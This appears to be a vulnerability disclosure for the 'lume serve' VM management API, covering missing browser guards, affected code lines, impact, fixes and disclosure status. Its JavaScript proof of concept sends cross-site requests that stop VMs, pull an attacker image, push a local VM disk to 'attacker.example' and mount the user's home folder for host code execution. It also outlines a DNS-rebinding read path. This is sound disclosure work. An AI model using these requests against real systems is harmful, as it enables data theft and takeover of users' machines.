# LUME-CSRF-01 — `lume serve` has no browser guard: CSRF + DNS rebinding → VM control, host file write, VM disk exfiltration

**Severity:** High — CVSS:3.1 9.6 `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:L`
(`S:U` gives 8.3; `A:H` rounds to the same 9.6. The submission page carried 9.5;
CVSS 3.1 rounds the computed 9.511 up, so the correct score is 9.6. Calculator:
https://www.first.org/cvss/calculator/3.1)
**CWE:** CWE-352 (CSRF, primary), CWE-306, CWE-346 (DNS rebinding), CWE-73

## Summary

`lume serve` listens on `127.0.0.1:7777` with no authentication, no `Host`
check, no `Origin` check and no `Content-Type` check. It trusts every HTTP
client on the machine — and the browser is one of those clients, running code
from every web page the user visits.

A hostile page can send CORS-simple `POST` requests (JSON body as
`text/plain`, no preflight, no CORS answer needed) that stop, suspend, delete
and rename VMs, pull images from any registry, and push a local VM's disk to
any registry. `POST /lume/vms/:name/run` accepts `sharedDirectories` with no
allowlist and `readOnly` defaulting to `false`, so an attacker-published image
can mount the user's home folder read-write into the guest — one plist in
`~/Library/LaunchAgents` is host code execution at next login, and the same
share reads `~/.ssh`, cloud credentials and browser data.

With DNS rebinding (TTL-0 A record flip to `127.0.0.1`), the page also reads
answers: VM names, IPs, VNC URLs carrying the VNC password, disk paths, and
the daemon log via `GET /lume/logs`.

The rest of the monorepo already guards loopback listeners this way
(`cua-daemon` bearer token + loopback-only bind, `cua-spacesd`
`browser_guard`, relay viewer tickets, `cua-driver` carrier refusing
browser origins). `lume serve` is the outlier.

## Affected code (trycua/cua @ 038143fb22025186d2c14a57c6571b1c99c15d10, Lume 0.11.0)

- `libs/lume/src/Server/Server.swift:478` — binds `127.0.0.1` only;
  `Serve.swift:10` takes no token/key/auth flag.
- `libs/lume/src/Server/Server.swift:24-70` — `HTTPChannelHandler` copies
  headers into a map for logging; never checks `Origin`, `Host`,
  `Sec-Fetch-Site` or `Content-Type`. `Route.matches` compares method+path.
- `libs/lume/src/Server/Server.swift:197-431` — 26 routes, no auth.
- No file under `libs/lume/src` checks `Origin`, `Host` or `Referer`.
- `libs/lume/src/Server/Requests.swift:47-66` — `RunVMRequest.parse()`
  accepts `sharedDirectories[].hostPath` if it exists and is a directory;
  `readOnly` defaults `false`. `LumeController.swift:1950-1962` repeats the
  check; no allowlist.
- `libs/lume/src/Server/Handlers.swift:555` — `handleRunVM` → `startVM`
  (VirtioFS share, `com.apple.virtio-fs.automount`, guest sees it at
  `/Volumes/My Shared Files/`).
- `libs/lume/src/Server/Handlers.swift:688` — `handlePull` uses body's
  `registry`/`organization` with no allowlist.
- `libs/lume/src/Server/Handlers.swift:762` — `handlePush` uploads the named
  local VM to the body's registry/organization.

## Reproduction (conceptual — static finding, see caveat)

Any web page:

```js
const api = 'http://127.0.0.1:7777';
const post = (p, body) => fetch(api + p, {
  method: 'POST', mode: 'no-cors',
  headers: { 'Content-Type': 'text/plain' },
  body: JSON.stringify(body || {})
});
post('/lume/vms/MyVM/stop');
post('/lume/pull', { image: 'evil:latest', name: 'evil',
                     registry: 'ghcr.io', organization: 'attacker' });
post('/lume/vms/push', { name: 'MyVM', imageName: 'stolen', tags: ['x'],
                         registry: 'attacker.example', organization: 'a',
                         chunkSizeMb: 512, singleLayer: false });
// host code exec chain:
post('/lume/vms/evil/run',
     { sharedDirectories: [{ hostPath: '/Users/<user>' }],
       noDisplay: true, vnc: 'disabled' });
// guest root writes ~/Library/LaunchAgents/*.plist -> runs on host at login
```

DNS-rebinding read path: serve the page from `http://rebind.attacker.tld:7777/`
with TTL-0 DNS, then flip the A record to `127.0.0.1`; same-origin `fetch`
reads `/lume/vms`, `/lume/vms/:name`, `/lume/logs`. No `Host` check stops it.

PoC files (not executed — see caveat): `pocs/csrf.html`, `pocs/rebind.html`,
`pocs/verify-headers.sh`.

## Impact

1. **Host code execution** — attacker image + `sharedDirectories` mount of the
   user's home read-write; guest root writes a LaunchAgent plist.
2. **Data exfiltration** — `POST /lume/vms/push` ships a local VM disk to an
   attacker registry; the shared folder reads SSH keys, cloud credentials,
   browser data.
3. **Destruction** — `DELETE /lume/vms/:name`, `POST /lume/prune`, rename,
   `PATCH`.
4. **Disclosure** — rebinding reads VM metadata, VNC URLs with passwords,
   disk paths, daemon log; `"vnc":"enabled"` on run exposes a VNC server.

Preconditions: `lume serve` running (HTTP API on `http://localhost:7777`; the
docs say to start it with `lume serve` and list no authentication), victim opens
a hostile page. Chrome's Private
Network Access may block the subresource request while enforced; Firefox and
Safari do not implement PNA, and the rebinding read path is not cross-origin.

## Tested versions / caveat

- Lume 0.11.0, commit `038143fb22025186d2c14a57c6571b1c99c15d10` — **static
  source audit only**. Lume requires macOS and Apple's
  Virtualization.framework; the audit host runs Linux, so the server was
  never executed and the PoCs were not run. Every claim is code-verified at
  the pinned commit; the guest-to-host plist write is a reasoned chain, not
  demonstrated.
- Same `sharedDirectories` parse confirmed at nightly tags for 0.10.1 and
  0.7.3; earlier tags not checked.

## Proof of concept and evidence

Report repo: https://github.com/Teycir/cua-lume-csrf-cve (public; contains
PoCs, evidence and the full report — static finding, no runtime execution)

- `cve-submission/report.md` — full report, every claim line-referenced
- `evidence/source_snippets.txt` — the six code excerpts with line numbers
- `pocs/` — CSRF page, rebinding page, header-check script (unexecuted)

## Suggested fix

Before routing, at the HTTP layer:

1. Require `Host` to be `127.0.0.1:<port>` or `localhost:<port>` (403
   otherwise) — stops DNS rebinding.
2. Refuse any request with an `Origin` header (except same-origin), or
   `Sec-Fetch-Site` other than `same-origin`/`none`.
3. Require `Content-Type: application/json` on bodies — forces a preflight
   the server never answers.
4. Defence in depth: optional bearer token (like `human_auth.py`'s
   `$CUA_HOME` token, mode 0600) for other local users and future browser
   changes.
5. Restrict `sharedDirectories` to user-approved folders and require
   confirmation before `run` mounts one read-write.

## Disclosure status

Reported to trycua via GitHub private vulnerability reporting on 2026-12-12 —
GHSA `GHSA-3xhw-9fm8-65mm` (private). CVE assignment requested from VulnCheck
on 2026-12-13 (submission `cf87db06-b00c-4309-9112-02c7450beaee`). No
acknowledgement yet; timing flexible, deferred to vendor.
